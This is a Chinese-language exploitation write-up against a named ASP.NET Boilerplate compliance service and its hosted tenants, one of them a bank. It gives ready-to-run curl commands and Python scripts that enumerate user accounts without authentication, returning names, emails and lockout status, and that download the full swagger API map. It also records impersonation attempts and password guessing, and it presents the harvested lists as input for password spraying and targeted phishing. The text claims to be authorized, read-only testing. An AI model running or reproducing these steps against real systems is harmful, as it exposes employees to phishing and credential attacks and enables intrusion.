# WorldSys apicompliance（ABP）未授权账号枚举 + swagger 全量 API 地图

## 指纹
- ASP.NET Boilerplate（ABP）标准路由：`/api/services/app/<Service>/<Method>`、`/api/TokenAuth/Authenticate`
- 未登录错误体：`{"result":null,"success":false,"error":{"message":"El usuario actual no ha iniciado sesión en la aplicación!"},"unAuthorizedRequest":true}`（401）
- 权限失败：`{"error":{"message":"...","details":"...","permissionName":"..."}}` + 403
- 多租户结构：`<tenancy>.apicompliance.<domain>` 与厂商级 `www.apicompliance.<domain>` 等多子域，**子域自身即租户上下文**

## 复现步骤

### 0. 变量
```bash
HOST=www.apicompliance.worldsysweb.com              # host（厂商级）入口
TENANT_HOST=<tenancy>.apicompliance.worldsysweb.com # 任一已知租户子域
```

### 1. 确认 host 上下文（判断拿到的是厂商账号还是某租户账号）
```bash
curl -sS -k "https://$HOST/api/services/app/Session/GetCurrentLoginInformations"
# → 200 {"result":{"user":null,"tenant":null,"application":{"version":"13.1.0"}}}
# tenant=null 即 host 视角；若某子域返回 tenant 对象则是租户视角
```

### 2. 匿名枚举宿主级账号（核心）
```bash
curl -sS -k "https://$HOST/api/services/app/User/GetUsersForSelect" \
  -H 'Accept: application/json' | tee users_host.json
```
判据：HTTP 200，`result` 为数组，每项形如
```json
{"id":5,"name":"...","surname":"...","userName":"admin",
 "emailAddress":"<REDACTED>@<vendor-domain>","isActive":true,
 "creationTime":"...","lockoutEndDateUtc":"..."}
```
实测规模：host 44 条（含超管 admin id=5）。字段可直接用于口令审计排程（看 isActive、lockoutEndDateUtc）。

### 3. 按 id 批量解析显示名（第二个同样缺权限的端点）
```bash
curl -sS -k "https://$HOST/api/services/app/User/GetUsersWithIds?Ids=12&Ids=581&Ids=773"
# → 200 {"result":{"items":[{"userDisplayName":"...","id":12}, ...]}}
```
可对自增 id 连续枚举，把 id 与真实姓名/账号关联起来（id 与 userName 常不一致，补全后才能做定向钓鱼）。

### 4. 匿名枚举任意已知租户子域（本条目关键点）
```bash
curl -sS -k "https://$TENANT_HOST/api/services/app/User/GetUsersForSelect" \
  -H 'Accept: application/json'
```
判据：200，返回**该租户**全部账号 + 真实员工邮箱（实测某银行租户 7 条：admin、业务查询、商务、反洗钱、测试、API 账号各一）。
说明：子域本身携带租户解析，**不带任何 Authorization 也成立**；带该租户 JWT 打 host 域名是另一条等价路径（host + 令牌 → 按令牌租户过滤）。两条路径都未校验“查看用户”权限。
任意已知 tenancyName（客户域名、前端配置、邮件、swagger 的 Tenant 接口）都可复制本步。

### 5. 匿名取 OpenAPI 文档（完整内部 API 地图）
```bash
curl -sS -k -o swagger.json -w '%{http_code} %{size_download}\n' \
  "https://$HOST/swagger/v1/swagger.json"
head -c 200 swagger.json
# 实测：200 2621054B，{"openapi":"3.0.1","info":{"title":"Compliance API","version":"v1"}...
```
离线统计（不要用浏览器渲染 2.6MB JSON）：
```bash
python3 - <<'PY'
import json, collections
d = json.load(open('swagger.json'))
paths = d.get('paths', {})
groups = collections.Counter()
for p in paths:
    if p.startswith('/api/services/app/'):
        groups[p.split('/')[4]] += 1
print('operations:', len(paths))
print('service groups:', len(groups))
print('securitySchemes:', d.get('components', {}).get('securitySchemes'))
print('ops with security:', sum(1 for v in paths.values()
      for op in v.values() if isinstance(op, dict) and op.get('security')))
for g, n in groups.most_common(15): print(f'{n:4d} {g}')
PY
# 实测：operations 1203 / service groups 130 / securitySchemes None / ops with security 0
# 高价值分组：User、Role、Tenant、AuditLog、Edition、Sessions、ChoReport、LdiBatch
```

从文档里筛出“查询类且无 security 声明”的方法作为候选：
```bash
python3 - <<'PY'
import json
d = json.load(open('swagger.json'))
for p, v in d['paths'].items():
    for m, op in v.items():
        if not isinstance(op, dict): continue
        if op.get('security'): continue
        if any(k in p.lower() for k in ('getusers', 'getroles', 'gettenants', 'getaudit')):
            print(m.upper(), p, op.get('operationId', ''))
PY
```
注：本实例 swagger 的 security 声明整体为空（securitySchemes=null），所以“有无 security”不能作为判据，必须实测响应码。

### 6. 阴性对照（必须做，同时界定可利用上限）
```bash
# a) 同主机管理端点匿名应 401
for p in Tenant/GetTenants Role/GetRoles AuditLog/GetAuditLogs HostSettings/GetAllSettings User/GetUserForEdit; do
  curl -sS -k -o /dev/null -w "$p %{http_code}\n" "https://$HOST/api/services/app/$p"
done
# 实测：全部 401

# b) 写/管理类 POST 匿名应 401
curl -sS -k -o /dev/null -w '%{http_code}\n' -X POST \
  "https://$HOST/api/services/app/User/GetUsers" -H 'Content-Type: application/json' -d '{}'
# 实测：401

# c) 用枚举到的 id 试图冒泡成用户会话 → 403（不能直接提权）
curl -sS -k -X POST "https://$HOST/api/services/app/Account/ImpersonateUser" \
  -H 'Authorization: Bearer <某租户 JWT>' -H 'Content-Type: application/json' \
  -d '{"userId":12,"tenantId":728}'
# 实测：403，error.permissionName 相关（"Inicio de sesión para usuarios" 一类）
# 同理 ImpersonateTenant 也是 403
```
a/b 与「User/GetUsersForSelect 稳定 200」同时成立，才能定性为“端点级漏加 AbpAuthorize”，而不是全站匿名或 WAF 假 200；c 403 说明枚举结果不能直接换取权限。

## 判定要点
1. swagger.json 无 Authorization 返回 200 且 `securitySchemes` 为空 → API 文档本身预认证可取，等于免费拿到权限管理面与数据面的完整签名。
2. `GetUsersForSelect` 在两种上下文（host 匿名 / 租户子域匿名）下都返回业务数据 → 缺 `[AbpAuthorize]`，不是租户隔离问题，也不是需要令牌才能触发的问题。
3. 同主机其他端点保持 401/403 → 属端点级遗漏，可点名为具体方法。
4. 影响面：厂商与各托管租户的员工真实姓名/邮箱/账号/启用状态/锁定时间清单，可直接喂给口令喷洒与钓鱼；配合 swagger 的 Tenant/Role/AuditLog 签名可规划后续越权测试。
5. 兑现上限（实测）：枚举本身不产生会话。按厂商名+年份构造的候选口令对 host 启用账号与某租户账号逐一轮询，全部 401；回读 lockoutEndDateUtc 无新增锁定（既有锁定时间早于测试且已过期），即该实例未见基于锁定状态的口令 oracle，也未打锁任何账号。价值定位为「目标清单 + API 地图」，供授权范围内定向钓鱼/口令审计。

## 失败/误报排查
- **401 且错误体为 ABP 未登录文案**：该实例可能已给这两个方法补了权限，换其他“下拉框/辅助”方法（GetUsersWithIds、GetRolesForSelect、Edition/GetEditions 等）再试。
- **404**：生产环境常关 swagger，试 `/swagger/index.html`、`/api/swagger.json`，或从前端 bundle 抓 `/api/services/app/` 字符串。
- **200 但 body 是固定字节 HTML/SPA 首页**：网关路由回落，不是泄露，必须校验 Content-Type 与 JSON 结构。
- **403 permissionName**：权限特性存在，说明方向对但方法选错。
- **租户子域返回 host 账号 / 500**：该子域未绑定或统一网关归到 host，非漏洞。
- **502/超时**：前置 WAF，带浏览器 UA + `Accept: application/json` 重试，控制速率。

## 注意
- 全程只读；账号清单仅用于授权范围内的口令审计与社工风险评估，勿直接批量爆破。
- 2.6MB 文档请离线解析，避免反复拉取。
- 与本集群 ChoReport 多租户越权（跨租户读 PII，需租户低权 JWT）是**两个独立问题**：本条是零凭据可达的账号枚举 + API 文档暴露。